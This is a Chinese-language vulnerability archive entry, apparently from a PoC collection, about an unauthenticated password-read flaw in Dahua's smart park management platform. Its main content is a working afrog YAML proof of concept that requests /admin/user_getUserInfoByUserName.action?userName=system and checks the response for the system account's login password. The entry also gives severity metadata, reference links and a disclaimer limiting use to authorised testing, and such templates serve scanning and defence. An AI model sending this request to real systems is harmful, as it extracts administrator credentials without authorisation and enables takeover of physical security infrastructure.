---
title: 'dahua-zhyq-password-disclosure: 大华智慧园区任意密码读取攻击'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-password-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/46SGyngZCsVymyMBceazT1u7vjW4dhGD-W02vklx_IyhnmE5vdHBjXqvFZIrYRTHKNJoZIyfsd_GQli_w-yua4NpQ6rg5il1SDkpE2v-GOUARl0SYVnErtaSxvjrEZAVg8c61Ic
references:
- https://www.cnblogs.com/fuchangjiang/p/17676995.html
- https://blog.csdn.net/2201_75756681/article/details/135405777
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0user_getUserInfoByUserName.action%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E8%AF%BB%E5%8F%96.md
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E4%BB%BB%E6%84%8F%E5%AF%86%E7%A0%81%E8%AF%BB%E5%8F%96%E6%94%BB%E5%87%BB.md
- https://www.cnblogs.com/gloves7/p/18951898
- https://stack.chaitin.com/vuldb/detail/592572e6-12d4-465c-ab45-b171b1d1b31d
- https://blog.csdn.net/2301_80127209/article/details/137135092
---

# dahua-zhyq-password-disclosure: 大华智慧园区任意密码读取攻击

> 数据来源：[BiuPoC](https://poc.biu.life/ti/46SGyngZCsVymyMBceazT1u7vjW4dhGD-W02vklx_IyhnmE5vdHBjXqvFZIrYRTHKNJoZIyfsd_GQli_w-yua4NpQ6rg5il1SDkpE2v-GOUARl0SYVnErtaSxvjrEZAVg8c61Ic) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

后台登录页面：http://xx.x.x.x/admin/login_login.action

## PoC

```yaml
id: dahua-zhyq-password-disclosure

info:
  name: 大华智慧园区任意密码读取攻击
  author: zan8in
  severity: high
  verified: true
  description: |-
    后台登录页面：http://xx.x.x.x/admin/login_login.action
  tags: dahua,disclosure
  created: 2023/08/22

rules:
  r0:
    request:
      method: GET
      path: /admin/user_getUserInfoByUserName.action?userName=system
    expression: response.status == 200 && response.body.bcontains(b'"loginName":"system"') && response.body.bcontains(b'"loginPass":')
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-zhyq-password-disclosure-大华智慧园区任意密码读取攻击.yaml`](../../pocs/2025/2025_dahua-zhyq-password-disclosure-大华智慧园区任意密码读取攻击.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-password-disclosure.yaml
- https://www.cnblogs.com/fuchangjiang/p/17676995.html
- https://blog.csdn.net/2201_75756681/article/details/135405777
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0user_getUserInfoByUserName.action%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E8%AF%BB%E5%8F%96.md
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E4%BB%BB%E6%84%8F%E5%AF%86%E7%A0%81%E8%AF%BB%E5%8F%96%E6%94%BB%E5%87%BB.md
- https://www.cnblogs.com/gloves7/p/18951898
- https://stack.chaitin.com/vuldb/detail/592572e6-12d4-465c-ab45-b171b1d1b31d
- https://blog.csdn.net/2301_80127209/article/details/137135092
